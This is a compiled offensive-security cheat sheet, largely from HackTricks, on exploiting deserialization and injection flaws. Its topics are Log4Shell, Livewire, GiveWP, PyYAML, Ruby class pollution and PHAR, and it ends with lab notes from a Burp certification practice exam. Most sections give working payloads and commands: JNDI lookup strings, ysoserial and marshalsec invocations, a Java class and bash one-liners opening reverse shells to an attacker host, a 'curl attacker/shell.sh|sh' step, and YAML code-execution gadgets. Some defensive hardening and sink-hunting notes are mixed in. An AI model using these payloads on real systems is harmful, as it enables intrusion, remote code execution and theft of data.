This vulnerability is very easy to discover if unprotected because it will send at least a **DNS request** to the address you indicate in your payload. Therefore, payloads like: - `${jndi:ldap://x${hostName}.L4J.lt4aev8pktxcq2qlpdr5qu5ya.canarytokens.com/a}` (using [canarytokens.com](https://canarytokens.org/generate)) - `${jndi:ldap://c72gqsaum5n94mgp67m0c8no4hoyyyyyn.interact.sh}` (using [interactsh](https://github.com/projectdiscovery/interactsh)) - `${jndi:ldap://abpb84w6lqp66p0ylo715m5osfy5mu.burpcollaborator.net}` (using Burp Suite) - `${jndi:ldap://2j4ayo.dnslog.cn}` (using [dnslog](http://dnslog.cn)) - `${jndi:ldap://log4shell.huntress.com:1389/hostname=${env:HOSTNAME}/fe47f5ee-efd7-42ee-9897-22d18976c520}` using (using [huntress](https://log4shell.huntress.com)) Note that **even if a DNS request is received that doesn't mean the application is exploitable** (or even vulnerable), you will need to try to exploit it. > [!TIP] > Remember that to **exploit version 2.15** you need to add the **localhost check bypass**: ${jndi:ldap://**127.0.0.1#**...}

> Source: HackTricks

---

## **Local Discovery**

Search for **local vulnerable versions** of the library with:

```bash
find / -name "log4j-core*.jar" 2>/dev/null | grep -E "log4j\-core\-(1\.[^0]|2\.[0-9][^0-9]|2\.1[0-6])"
```

> Source: HackTricks

---

## RCE - **JNDIExploit**

> [!TIP] > Note that for some reason the author removed this project from github after the discovery of log4shell. You can find a cached version in [https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/tag/v1.2](https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/tag/v1.2) but if you want to respect the decision of the author use a different method to exploit this vuln. > > The source code is not available in the Wayback Machine snapshot. Analyze a trustworthy recovered copy before use, or choose another tool instead of executing an unaudited JAR. For this example you can just run this **vulnerable web server to log4shell** in port 8080: [https://github.com/christophetd/log4shell-vulnerable-app](https://github.com/christophetd/log4shell-vulnerable-app) (_in the README you will find how to run it_). This vulnerable app is logging with a vulnerable version of log4shell the content of the HTTP request header _X-Api-Version_. Then, you can download the **JNDIExploit** jar file and execute it with: ```bash wget …
```

> Source: HackTricks

---

## RCE - JNDI-Exploit-Kit <a href="#rce__jndiexploitkit_33" id="rce__jndiexploitkit_33"></a>

In a similar way to the previous exploit, you can try to use [**JNDI-Exploit-Kit**](https://github.com/pimps/JNDI-Exploit-Kit) to exploit this vulnerability.\ You can generate the URLs to send to the victim running:

```bash
# Get reverse shell in port 4444 (only unix) java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -L 172.17.0.1:1389 -J 172.17.0.1:8888 -S 172.17.0.1:4444 # Execute command java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -L 172.17.0.1:1389 -J 172.17.0.1:8888 -C "touch /tmp/log4shell"
```

_This attack using a custom generated java object will work in labs like the **THM solar room**. However, this won’t generally work (as by default Java is not configured to load remote codebase using LDAP) I think because it’s not abusing a trusted class to execute arbitrary code._

> Source: HackTricks

---

## RCE - Marshalsec with custom payload

You can test this in the **THM box:** [**https://tryhackme.com/room/solar**](https://tryhackme.com/room/solar) Use the tool [**marshalsec**](https://github.com/mbechler/marshalsec) (jar version available [**here**](https://github.com/RandomRobbieBF/marshalsec-jar)). This approach establishes a LDAP referral server to redirect connections to a secondary HTTP server where the exploit will be hosted:

```bash
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://<your_ip_http_server>:8000/#Exploit"
```

To prompt the target to load a reverse shell code, craft a Java file named `Exploit.java` with the content below:

```java
public class Exploit { static { try { java.lang.Runtime.getRuntime().exec("nc -e /bin/bash YOUR.ATTACKER.IP.ADDRESS 9999"); } catch (Exception e) { e.printStackTrace(); } } }
```

Compile the Java file into a class file using: `javac Exploit.java -source 8 -target 8`. Next, initiate a **HTTP server** in the directory containing the class file with: `python3 -m http.server`. Ensure the **marshalsec LDAP server** references this HTTP server. Trigger the execution of the exploit class on the susceptible web server by dispatching a payload …

> Source: HackTricks

---

## RCE - ysoserial & JNDI-Exploit-Kit

This option is useful against applications on Java versions configured to trust only specified classes. **ysoserial** generates serialized graphs of trusted classes that can act as gadgets for **arbitrary code execution**; the target application must have the gadget class used by ysoserial on its classpath. Using **ysoserial** or [**ysoserial-modified**](https://github.com/pimps/ysoserial-modified) you can create the deserialization exploit that will be downloaded by JNDI:

```bash
# Rev shell via CommonsCollections5 java -jar ysoserial-modified.jar CommonsCollections5 bash 'bash -i >& /dev/tcp/10.10.14.10/7878 0>&1' > /tmp/cc5.ser
```

Use [**JNDI-Exploit-Kit**](https://github.com/pimps/JNDI-Exploit-Kit) to generate **JNDI links** where payloads wait for connections from vulnerable machines. The kit can serve its **automatically generated exploits** or **custom deserialization payloads** generated manually or with ysoserial.

```bash
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -L 10.10.14.10:1389 -P /tmp/cc5.ser
```

.png>) Now you can easily use a generated JNDI link to exploit the vulnerability and obtain a **reverse shell** just sending to a vulnerable version of log4j: …

> Source: HackTricks

---

## RCE Information

> [!TIP] > Hosts running on JDK versions above 6u141, 7u131, or 8u121 are safeguarded against the LDAP class loading attack vector. This is due to the default deactivation of `com.sun.jndi.ldap.object.trustURLCodebase`, which prevents JNDI from loading a remote codebase via LDAP. However, it's crucial to note that these versions are **not protected against the deserialization attack vector**. > > For attackers aiming to exploit these higher JDK versions, it's necessary to leverage a **trusted gadget** within the Java application. Tools like ysoserial or JNDIExploit are often used for this purpose. On the contrary, exploiting lower JDK versions is relatively easier as these versions can be manipulated to load and execute arbitrary classes. > > For **more information** (_like limitations on RMI and CORBA vectors_) **check the previous JNDI Naming Reference section** or [https://jfrog.com/blog/log4shell-0-day-vulnerability-all-you-need-to-know/](https://jfrog.com/blog/log4shell-0-day-vulnerability-all-you-need-to-know/)

> Source: HackTricks

---

## [CVE-2021-4104](https://nvd.nist.gov/vuln/detail/CVE-2021-4104) **\[High]**

Affecting **Log4j 1.x versions** in non-default configurations using `JMSAppender`, this CVE is an untrusted deserialization flaw. No fix is available for the 1.x branch, which is end-of-life, and upgrading to `log4j-core 2.17.0` is recommended.

> Source: HackTricks

---

## [CVE-2021-42550](https://nvd.nist.gov/vuln/detail/CVE-2021-42550) **\[Moderate]**

This vulnerability affects the **Logback logging framework**, a successor to Log4j 1.x. Previously thought to be safe, the framework was found vulnerable, and newer versions (1.3.0-alpha11 and 1.2.9) have been released to address the issue.

> Source: HackTricks

---

## [CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228) **\[Critical]**

This vulnerability is a critical **untrusted deserialization flaw** in the `log4j-core` component, affecting versions from 2.0-beta9 to 2.14.1. It allows **remote code execution (RCE)**, enabling attackers to take over systems. The issue was reported by Chen Zhaojun from Alibaba Cloud Security Team and affects various Apache frameworks. The initial fix in version 2.15.0 was incomplete. Sigma rules for defense are available ([Rule 1](https://github.com/SigmaHQ/sigma/blob/master/rules/web/web_cve_2021_44228_log4j_fields.yml), [Rule 2](https://github.com/SigmaHQ/sigma/blob/master/rules/web/web_cve_2021_44228_log4j.yml)).

> Source: HackTricks

---

## [CVE-2021-44832](https://checkmarx.com/blog/cve-2021-44832-apache-log4j-2-17-0-arbitrary-code-execution-via-jdbcappender-datasource-element/)

Affecting log4j version 2.17, this CVE requires the attacker to control the configuration file of log4j. It involves potential arbitrary code execution via a configured JDBCAppender. More details are available in the [Checkmarx blog post](https://checkmarx.com/blog/cve-2021-44832-apache-log4j-2-17-0-arbitrary-code-execution-via-jdbcappender-datasource-element/).

> Source: HackTricks

---

## [CVE-2021-45046](https://nvd.nist.gov/vuln/detail/CVE-2021-45046) **\[Critical]**

Initially rated low but later upgraded to critical, this CVE is a **Denial of Service (DoS)** flaw resulting from an incomplete fix in 2.15.0 for CVE-2021-44228. It affects non-default configurations, allowing attackers to cause DoS attacks through crafted payloads. A [tweet](https://twitter.com/marcioalm/status/1471740771581652995) showcases a bypass method. The issue is resolved in versions 2.16.0 and 2.12.2 by removing message lookup patterns and disabling JNDI by default.

> Source: HackTricks

---

## Post-Log4Shell Exploitation

In this [**CTF writeup**](https://intrigus.org/research/2022/07/18/google-ctf-2022-log4j2-writeup/) is well explained how it's potentially **possible** to **abuse** some features of **Log4J**. The [**security page**](https://logging.apache.org/log4j/2.x/security.html) of Log4j has some interesting sentences: > From version 2.16.0 (for Java 8), the **message lookups feature has been completely removed**. **Lookups in configuration still work**. Furthermore, Log4j now disables access to JNDI by default. JNDI lookups in configuration now need to be enabled explicitly. > From version 2.17.0, (and 2.12.3 and 2.3.1 for Java 7 and Java 6), **only lookup strings in configuration are expanded recursively**; in any other usage, only the top-level lookup is resolved, and any nested lookups are not resolved. This means that by default you can **forget using any `jndi` exploit**. Moreover, to perform **recursive lookups** you need to have them configure. For example, in that CTF this was configured in the file log4j2.xml: ```xml <Console name="Console" target="SYSTEM_ERR"> <PatternLayout pattern="%d{HH:mm:ss.SSS} %-5level %logger{36} executing ${sys:cmd} - %msg %n"> </PatternLayout> </Console> …
```

> Source: HackTricks

---

## Conversion Patterns Exceptions

Just to mention it, you could also inject new [**conversion patterns**](https://logging.apache.org/log4j/2.x/manual/layouts.html#PatternLayout) and trigger exceptions that will be logged to `stdout`. For example: .png>) This did not exfiltrate data inside the error message because the lookup was not resolved before the conversion pattern, but it can still provide a behavioral detection signal.

> Source: HackTricks

---

## Conversion Patterns Regexes

However, some **conversion patterns support regular expressions**. They can be used to infer lookup data through **binary-search** or **time-based** behavior. - **Binary search via exception messages** The **`%replace`** conversion pattern can **replace content in a string** using regular expressions. Its form is `replace{pattern}{regex}{substitution}`.\ Abusing this behaviour you could make replace **trigger an exception if the regex matched** anything inside the string (and no exception if it wasn't found) like this:

```bash
%replace{${env:FLAG}}{^CTF.*}{${error}} # The string searched is the env FLAG, the regex searched is ^CTF.* ## and ONLY if it's found ${error} will be resolved with will trigger an exception
```

- **Time-based** As mentioned above, **`%replace`** supports regular expressions. A payload from the [**ReDoS page**](../regular-expression-denial-of-service-redos.md) can therefore cause a **timeout** when a guessed flag prefix matches.\ For example, a payload like `%replace{${env:FLAG}}{^(?=CTF)((.`_`)`_`)*salt$}{asd}` would trigger a **timeout** in that CTF. In this [**writeup**](https://intrigus.org/research/2022/07/18/google-ctf-2022-log4j2-writeup/), instead of …

> Source: HackTricks

---

## Env Lookups

In [this CTF](https://sigflag.at/blog/2022/writeup-googlectf2022-log4j/) the attacker controlled the value of `${sys:cmd}` and needed to exfiltrate the flag from an environment variable.\ As shown in the [**previous payloads**](jndi-java-naming-and-directory-interface-and-log4shell.md#verification), lookup syntax can access environment variables, for example **`${env:FLAG}`**. This did not directly solve the CTF challenge, but it can be useful in other environments.

> Source: HackTricks

---

## Exfiltration in Exceptions

In the CTF, the attacker **could not access the Java application's stderr** through Log4j, but the Python wrapper printed Log4j **exceptions written to stdout**. Triggering an exception therefore exposed its content. One payload used to exfiltrate the flag was **`${java:${env:FLAG}}`**: because a lookup such as **`${java:CTF{blahblah}}`** does not exist, the resulting exception reveals the lookup value. .png>)

> Source: HackTricks

---

## High-value pre-auth target: Filament login forms

Applications built on top of Livewire often expose an even easier pre-auth surface than a toy `public $count;` property. For example, Filament login pages commonly hydrate a weakly typed `$form` object that is already serialized as a `form` tuple in the snapshot. That removes the "scalar -> array -> `arr` tuple" setup step entirely: - The snapshot already contains something like `{"form":[{...},{"s":"form","class":"App\\Livewire\\Forms\\LoginForm"}]}`. - An attacker can send `updates.form` with nested malicious tuples directly, because recursion will eventually reinterpret children such as `[payload, {"s":"clctn","class":"GuzzleHttp\\Psr7\\FnStream"}]`. - This is why pre-auth Livewire entrypoints that expose `FormObjectSynth` objects are especially attractive: they already provide both instantiation and public-property assignment.

> Source: HackTricks

---

## Patch analysis: preserve raw metadata during update recursion

The fix introduces a dedicated `hydratePropertyUpdate()` path so nested update values no longer call generic `hydrate($child, ...)` on attacker-controlled children:

```php
protected function hydratePropertyUpdate($valueOrTuple, $context, $path, $raw) { if (! Utils::isSyntheticTuple($value = $tuple = $valueOrTuple)) return $value; [$value, $meta] = $tuple; $synth = $this->propertySynth($meta['s'], $context, $path); return $synth->hydrate($value, $meta, function ($name, $child) use ($context, $path, $raw) { return $this->hydrateForUpdate($raw, "{$path}.{$name}", $child, $context); }); }
```

Security impact of the patch: - Nested updates are revalidated against the original raw snapshot path instead of trusting fresh attacker-supplied tuple metadata. - Recursive hydration no longer lets children redefine `s` or `class` mid-flight. - This blocks both arbitrary synthesizer switching and arbitrary class selection inside nested update arrays.

> Source: HackTricks

---

## Automating snapshot forgery

`synacktiv/laravel-crypto-killer` now ships a `livewire` mode that stitches everything:

```bash
./laravel_crypto_killer.py exploit -e livewire -k base64:APP_KEY \ -j request.json --function system -p "bash -c 'id'"
```

The tool parses the captured snapshot, injects the gadget tuples, recomputes the checksum, and prints a ready-to-send `/livewire/update` payload.

> Source: HackTricks

---

## Livepyre – end-to-end exploitation

[Livepyre](https://github.com/synacktiv/Livepyre) automates both the APP_KEY-less CVE and the signed-snapshot path: - Fingerprints the deployed Livewire version by parsing `<script src="/livewire/livewire.js?id=HASH">` (or `?v=HASH`) and mapping the hash to vulnerable releases. - Collects baseline snapshots by replaying benign actions and extracting `components[].snapshot`. - Generates either an `updates`-only payload (CVE-2025-54068) or a forged snapshot (known APP_KEY) embedding the phpggc chain. - If no object-typed parameter is found in a snapshot, Livepyre falls back to brute-forcing candidate params to reach a coercible property. Typical usage:

```bash
# CVE-2025-54068, unauthenticated python3 Livepyre.py -u https://target/livewire/component -f system -p id # Signed snapshot exploit with known APP_KEY python3 Livepyre.py -u https://target/livewire/component -a base64:APP_KEY \ -f system -p "bash -c 'curl attacker/shell.sh|sh'"
```

`-c/--check` runs a non-destructive probe, `-F` skips version gating, `-H` and `-P` add custom headers or proxies, and `--function/--param` customise the php function invoked by the gadget chain.

> Source: HackTricks

---

## PHP deserialization + spl_autoload_register + LFI/Gadget

We are in a situation where we found a **PHP deserialization in a webapp** with **no** library vulnerable to gadgets inside **`phpggc`**. However, in the same container there was a **different composer webapp with vulnerable libraries**. Therefore, the goal was to **load the composer loader of the other webapp** and abuse it to **load a gadget that will exploit that library with a gadget** from the webapp vulnerable to deserialization. Steps: - You have found a **deserialization** and there **isn’t any gadget** in the current app code - You can abuse a **`spl_autoload_register`** function like the following to **load any local file with `.php` extension** - For that you use a deserialization where the name of the class is going to be inside **`$name`**. You **cannot use "/" or "."** in a class name in a serialized object, but the **code** is **replacing** the **underscores** ("_") **for slashes** ("/"). So a class name such as `tmp_passwd` will be transformed into `/tmp/passwd.php` and the code will try to load it.\ A **gadget example** will be: **`O:10:"tmp_passwd":0:{}`** spl_autoload_register autoload example ```php spl_autoload_register(function ($name) { if …
```

> Source: HackTricks

---

## Recent phpggc goodies (2025)

- The **phpggc master branch keeps adding chains**: OpenCart/RCE2, Drupal/FD1/SQLI1/XXE1, WordPress/YoastSEO/FW1 and others landed in 2025 — useful when the target app shares vendor code with those projects. A quick way to search is `phpggc -l | grep -E "OpenCart|Drupal|Yoast"` (update your clone first). - When mixing gadgets across apps via autoloading, remember **private properties in gadget definitions may be dropped** when classes are re-declared differently in the target; edit the gadget’s `chain.php` to make properties `public` if the payload arrives with empty values (same trick shown above).

> Source: HackTricks

---

## GiveWP <3.14.2 unauthenticated POP chain to RCE (CVE-2024-5932)

**GiveWP** (WordPress donation plugin) up to **3.14.1** unserializes the user-controlled **`give_title`** field during `give_process_donation` without authentication. With the plugin’s dependencies autoloaded you get a **POP chain** that reaches a callable sink. - The EQSTLab PoC builds a chain using `Stripe\StripeObject` and `Give\Vendors\Faker\ValidGenerator`, sets the internal `\0*\0validator` to `shell_exec`, and tucks the attacker command in `Give\Onboarding\SettingsRepository` data. - POST the serialized payload as `give_title` to any donation form endpoint (e.g. `/donations/<slug>/`) with the offline gateway so no payment is attempted:

```http
POST /donations/the-things-we-need/ HTTP/1.1 Host: giveback.htb Content-Type: application/x-www-form-urlencoded amount=5&give-form-id=1&give-form-title=Any&give-gateway=offline&action=give_process_donation&give_title=O:31:"Stripe\StripeObject":1:{...serialized payload...}
```

- Output is **blind**, so use a **callback payload** such as a Bash reverse shell: `bash -c "bash -i >& /dev/tcp/ATTACKER/PORT 0>&1"` and listen with `nc -lnvp PORT`. - The same chain can delete arbitrary files by pointing the sink at `unlink`. Use **phpggc** or …

> Source: HackTricks

---

## RCE

Custom payloads can be created using Python YAML modules such as **PyYAML** or **ruamel.yaml**. These payloads can exploit vulnerabilities in systems that deserialize untrusted input without proper sanitization.

```python
import yaml import subprocess class Payload(object): def __reduce__(self): return (subprocess.Popen, ('ls',)) deserialized_data = yaml.dump(Payload()) # serializing data print(deserialized_data) # !!python/object/apply:subprocess.Popen # - ls print(yaml.unsafe_load(deserialized_data))
```

> Source: HackTricks

---

## Tool to create Payloads

The tool [https://github.com/j0lt-github/python-deserialization-attack-payload-generator](https://github.com/j0lt-github/python-deserialization-attack-payload-generator) can be used to generate python deserialization payloads to abuse **Pickle, PyYAML, jsonpickle and ruamel.yaml:**

```bash
python3 peas.py Enter RCE command :cat /root/flag.txt Enter operating system of target [linux/windows] . Default is linux :linux Want to base64 encode payload ? [N/y] : Enter File location and name to save :/tmp/example Select Module (Pickle, PyYAML, jsonpickle, ruamel.yaml, All) :All Done Saving file !!!! cat /tmp/example_jspick {"py/reduce": [{"py/type": "subprocess.Popen"}, {"py/tuple": [{"py/tuple": ["cat", "/root/flag.txt"]}]}]} cat /tmp/example_pick | base64 -w0 gASVNQAAAAAAAACMCnN1YnByb2Nlc3OUjAVQb3BlbpSTlIwDY2F0lIwOL3Jvb3QvZmxhZy50eHSUhpSFlFKULg== cat /tmp/example_yaml !!python/object/apply:subprocess.Popen - !!python/tuple - cat - /root/flag.txt
```

> Source: HackTricks

---

## `ruamel.yaml`

The same review mindset applies to **`ruamel.yaml`**. If you find `YAML(typ='unsafe')`, treat it as the equivalent of an unsafe PyYAML loader. Current `ruamel.yaml` documentation deprecates `typ='unsafe'` and recommends `typ='full'` for dumping registered Python classes; loading should use the safe default unless the application deliberately registers constructors.

> Source: HackTricks

---

## Basic Exploit

Example on how to **execute a sleep** when the target uses an unsafe loader:

```python
import yaml payload = '!!python/object/apply:time.sleep [2]' yaml.unsafe_load(payload) # Executed
```

If you need a blind/OOB check instead of a delay, swap the gadget for something that makes a network request, e.g. `urllib.request.urlopen`, or use `subprocess`/`os.system` if command execution is easier to observe.

> Source: HackTricks

---

## Hunting sinks in real codebases

```bash
rg -n "yaml\.(load|full_load|unsafe_load)|Loader=yaml\.(Loader|UnsafeLoader|FullLoader)|add_(multi_)?constructor|yaml_loader\s*=\s*yaml\.SafeLoader|YAML\(typ=['\"]unsafe['\"]\)" .
```

Also review wrappers and helper functions: a project may expose a YAML import or configuration feature that ultimately selects an unsafe loader, or it may remain exploitable because an appliance or vendored environment pins an old PyYAML release.

> Source: HackTricks

---

## Loader behaviour quick reference

| API | Behaviour | Offensive note | | --- | --- | --- | | `yaml.safe_load()` / `SafeLoader` | Only standard YAML types by default | Still review app-defined custom constructors/tags | | `yaml.full_load()` / `FullLoader` | Rejects Python object tags in modern PyYAML | **PyYAML < 5.4** had `FullLoader` bypasses | | `yaml.unsafe_load()` / `UnsafeLoader` / `Loader` | Reconstructs Python objects/functions | Treat it as an RCE sink | Class object deserialization example:

```python
import yaml data = '!!python/object/apply:builtins.range [1, 10, 1]' print(yaml.safe_load(data)) # ConstructorError print(yaml.full_load(data)) # ConstructorError in modern PyYAML print(yaml.unsafe_load(data)) # range(1, 10)
```

In current PyYAML, **`unsafe_load()`** is the intended API for reconstructing arbitrary Python-specific tags. `safe_load()` rejects them, and PyYAML **5.4** moved the remaining arbitrary Python tags out of `FullLoader`, closing the known `python/object/new` bypass represented below.

> Source: HackTricks

---

## PyYAML < 5.4: `FullLoader` / implicit `.load()` bypasses

The dangerous historical detail is that **`FullLoader` was not actually safe in PyYAML 5.1 to 5.3.1**. PyYAML removed `!!python/object/apply` from `FullLoader`, but researchers quickly showed that `!!python/object/new` was still enough to get code execution. So, when auditing old environments, vendored dependencies, appliances, or Docker images pinned to **PyYAML < 5.4**, treat **both** of these as suspicious: - `yaml.load(data)` in code written before explicit loaders were enforced - `yaml.load(data, Loader=yaml.FullLoader)` Example `FullLoader` bypass payloads: ```yaml !!python/object/new:tuple - !!python/object/new:map - !!python/name:eval - ["__import__('os').system('id')"] ``` ```yaml !!python/object/new:type args: ["z", !!python/tuple [], {"extend": !!python/name:exec }] listitems: "__import__('os').system('id')" ``` Another classic variant is: ```yaml !!python/object/new:str state: !!python/tuple - 'print(getattr(open("flag\x2etxt"), "read")())' - !!python/object/new:Warning state: update: !!python/name:exec ``` Or this **one-liner provided by @ishaack**: ```yaml !!python/object/new:str { state: !!python/tuple [ 'print(exec("print(o"+"pen(\"flag.txt\",\"r\").read())"))', …
```

> Source: HackTricks

---

## `safe_load()` can still become a sink with custom constructors

`safe_load()` only protects you from **PyYAML's built-in Python tags**. It does **not** protect you from **application-defined tags** registered on `SafeLoader`. During code review, grep for: - `yaml.add_constructor(...)` - `yaml.add_multi_constructor(...)` - subclasses of `yaml.YAMLObject` - `yaml_loader = yaml.SafeLoader` If the application registers tags like `!ENV`, `!include`, `!func`, or `!cmd`, attacker-controlled YAML may still reach **file reads**, **module imports**, **callable resolution**, or **OS command execution** through the custom constructor logic.

```python
import os import yaml def cmd(loader, node): return os.popen(loader.construct_scalar(node)).read() yaml.SafeLoader.add_constructor('!cmd', cmd) print(yaml.safe_load('result: !cmd "id"'))
```

That is no longer a generic PyYAML bug; it is now an **application gadget**. From an attacker's perspective, it is still a YAML deserialization sink.

> Source: HackTricks

---

## Hardening

Keep untrusted input as plain hashes and copy only schema-allowlisted leaves into explicitly named setters. Do not derive accessor names or call `send`/`public_send` from input keys, and do not recurse into arbitrary return values merely because `respond_to?` is true. A denylist containing only `class`, `superclass` and `subclasses` is brittle because application/library methods can expose alternative paths; validate the complete key tree and reject unknown keys, excessive depth, and unexpected container types. If dynamic configuration is required, merge into a fresh hash and construct a typed object only after validation.

> Source: HackTricks

---

## Merge on Attributes

Example: ```ruby # Code from https://blog.doyensec.com/2024/10/02/class-pollution-ruby.html # Comments added to exploit the merge on attributes require 'json' # Base class for both Admin and Regular users class Person attr_accessor :name, :age, :details def initialize(name:, age:, details:) @name = name @age = age @details = details end # Method to merge additional data into the object def merge_with(additional) recursive_merge(self, additional) end # Authorize based on the `to_s` method result def authorize if to_s == "Admin" puts "Access granted: #{@name} is an admin." else puts "Access denied: #{@name} is not an admin." end end # Health check that executes all protected methods using `instance_eval` def health_check protected_methods().each do |method| instance_eval(method.to_s) end end private # VULNERABLE FUNCTION that can be abused to merge attributes def recursive_merge(original, additional, current_obj = original) additional.each do |key, value| if value.is_a?(Hash) if current_obj.respond_to?(key) next_obj = current_obj.public_send(key) recursive_merge(original, value, next_obj) else new_object = Object.new current_obj.instance_variable_set("@#{key}", new_object) …
```

> Source: HackTricks

---

## ActiveSupport’s `deep_merge`

`Hash#deep_merge` is not vulnerable by itself because it only merges hashes. It becomes dangerous when application code subsequently turns every merged key into an accessor or writes it into an object, as in the following pattern.

```ruby
# Method to merge additional data into the object using ActiveSupport deep_merge def merge_with(other_object) merged_hash = to_h.deep_merge(other_object) merged_hash.each do |key, value| self.class.attr_accessor key instance_variable_set("@#{key}", value) end self end
```

> Source: HackTricks

---

## Hashie’s `deep_merge`

Hashie’s `deep_merge` method operates directly on object attributes rather than plain hashes. It **prevents replacement of methods** with attributes during a merge, with some **exceptions**: attributes ending in `_`, `!`, or `?` can still be merged into the object. A special case is the standalone **`_`** attribute, which normally returns a `Mash` object. Because it is one of the exceptions, an attacker can modify it. The following example shows how passing `{"_": "Admin"}` can satisfy the `_.to_s == "Admin"` authorization check: ```ruby require 'json' require 'hashie' # Base class for both Admin and Regular users class Person < Hashie::Mash # Method to merge additional data into the object using hashie def merge_with(other_object) deep_merge!(other_object) self end # Authorize based on to_s def authorize if _.to_s == "Admin" puts "Access granted: #{@name} is an admin." else puts "Access denied: #{@name} is not an admin." end end end # Admin class inherits from Person class Admin < Person def to_s "Admin" end end # Regular user class inherits from Person class User < Person def to_s "User" end end class JSONMergerApp def self.run(json_input) additional_object = …
```

> Source: HackTricks

---

## Poison the Classes <a href="#escaping-the-object-to-poison-the-class" id="escaping-the-object-to-poison-the-class"></a>

The following example defines **`Person`**, the **`Admin`** and **`Regular`** subclasses that inherit from it, and a separate **`KeySigner`** class: ```ruby require 'json' require 'sinatra/base' require 'net/http' # Base class for both Admin and Regular users class Person @@url = "http://default-url.com" attr_accessor :name, :age, :details def initialize(name:, age:, details:) @name = name @age = age @details = details end def self.url @@url end # Method to merge additional data into the object def merge_with(additional) recursive_merge(self, additional) end private # Recursive merge to modify instance variables def recursive_merge(original, additional, current_obj = original) additional.each do |key, value| if value.is_a?(Hash) if current_obj.respond_to?(key) next_obj = current_obj.public_send(key) recursive_merge(original, value, next_obj) else new_object = Object.new current_obj.instance_variable_set("@#{key}", new_object) current_obj.singleton_class.attr_accessor key end else current_obj.instance_variable_set("@#{key}", value) current_obj.singleton_class.attr_accessor key end end original end end class User < Person def initialize(name:, age:, details:) super(name: name, age: …
```

> Source: HackTricks

---

## Deterministic traversal with `rotate` chains

The **rotate-chains** technique from bi0sCTF 2025 replaces random `sample` selection with nested zero-argument calls to `Array#rotate`, followed by `first`. If a subclasses array is `[A, B, C]`, the method chain `rotate.rotate.first` deterministically selects `C` for that particular array snapshot. Repeating the request with offsets `0..n-1` enumerates every direct subclass, and the same construction can be placed at each level of a deep Rails inheritance tree. The chain only works when every traversed object exposes the required zero-argument methods (in particular `subclasses`). The following helper builds a selector for one level; wrap the terminal write from the deepest desired class back toward `Object` for multi-level traversal.

```ruby
require "json" def select_child(offset, tail) node = {"first" => tail} offset.times { node = {"rotate" => node} } {"subclasses" => node} end walk = {"signing_key" => "injected-signing-key"} walk = select_child(Integer(ARGV.fetch(0)), walk) puts JSON.generate({"class" => {"superclass" => {"superclass" => walk}}})
```

For the sample application, enumerate offsets and observe the signing endpoint (or another side channel) to identify success. …

> Source: HackTricks

---

## `phar://` Deserialization

PHAR (PHP Archive) files can store serialized PHP values as archive metadata. Before PHP 8.0, opening a PHAR through the stream wrapper could automatically deserialize that metadata; starting with PHP 8.0, metadata deserialization is deferred until `Phar::getMetadata()` is called. Consequently, the classic `phar://` object-injection technique applies primarily to PHP 7.x and older applications that pass attacker-controlled paths to filesystem functions such as `file_exists()`, `filesize()`, or `file_get_contents()`. On PHP 8.x, look instead for explicit calls to `Phar::getMetadata()` on an untrusted archive; PHP warns that doing so can execute code through object deserialization. Exploitation also requires a usable gadget class in the application. The following deliberately vulnerable example has a destructor that executes the value stored in `$data`:

```
php:vuln.php <?php class AnyClass { public $data = null; public function __construct($data) { $this->data = $data; } function __destruct() { system($this->data); } } filesize("phar://test.phar"); // Attacker-controlled path on affected PHP versions
```

The following script creates a PHAR whose metadata contains that object: …

> Source: HackTricks

---

## Bscp practice exam admin prefs gzip base64 java deserializat

Target class: Burp Suite Certified Practitioner practice-exam app (PortSwigger). Observed on instance 0afe002c044325c4811e6278005500dd. User-directed, training target — lab solve, hence trust=hypothesis. SINK / WIRE FORMAT - GET /admin sets cookie admin-prefs = URL-encoded base64 of GZIP of a Java-serialized lab.actions.common.serializable.AdminPrefs object. - Decode order confirmed: base64-decode -> bytes start 1f8b (gzip) -> gunzip -> stream starts aced0005 (Java serialization). - Server code is effectively: AdminPrefs p = (AdminPrefs) new ObjectInputStream(new GZIPInputStream(b64decode(cookie))).readObject(); - Cookie is only sent to /admin; GET /admin (authenticated) is the trigger. - The thrown exception message is rendered into the 500 body inside .... THIS IS THE KEY ORACLE.

---

## Bscp practice exam admin prefs gzip base64 java deserializat

… access log. 7. Result on this instance: /home/carlos/secret = solution-ak2SAWpN33p4aSjlZPci5tBgvdV84p3B -> POST /submitSolution answer=<it> -> {"correct":true}; banner flips is-notsolved -> is-solved. TOOLING NOTES - ysoserial-all on JDK 21 needs --add-opens java.base/java.lang, java.base/java.util, java.base/java.net, java.base/sun.reflect.annotation, java.xml/com.sun.org.apache.xalan.internal.xsltc.trax, java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime = ALL-UNNAMED, else IllegalAccessError on TemplatesImpl. - zsh: pass java flags as an array ("${OPTS[@]}"); an unquoted $OPTS is NOT word-split in zsh and mangles the flags (gives "Unknown module: ALL-UNNAMED"). - CommonsCollections5/Groovy1/AspectJWeaver/etc. fail to *generate* on JDK 21 (need extra opens e.g. java.management, or a JDK 8/11 to generate) — a generation failure is not evidence about the target.

---

## Bscp practice exam admin prefs gzip base64 java deserializat

CommonsCollections5/Groovy1/AspectJWeaver/etc. fail to *generate* on JDK 21 (need extra opens e.g. java.management, or a JDK 8/11 to generate) — a generation failure is not evidence about the target. PROVENANCE / HONESTY - A public study guide (botesjuan, BSCP study notes) suggested CommonsCollections3 or CC4 with 'wget http://OAST --post-file=/home/carlos/secret'. BOTH gadget suggestions DEAD-ENDED here. The working gadget (CC6/CC7/Beanutils1), the ClassCastException success signal, the gzip requirement, the brace trick and the URL-path exfil were all derived by observation on the target. - Note the guide's command form 'java -jar ysoserial.jar CC4 ... | base64 -w 0' omits gzip and would fail against this app ("Not in GZIP format").

---

## .NET Deserialization

> .NET serialization is the process of converting an object’s state into a format that can be easily stored or transmitted, such as XML, JSON, or binary. This serialized data can then be saved to a file, sent over a network, or stored in a database. Later, it can be deserialized to reconstruct the original object with its data intact. Serialization is widely used in .NET for tasks like caching, data transfer between applications, and session state management.

> Source: PayloadAllTheThings

---

## Detection

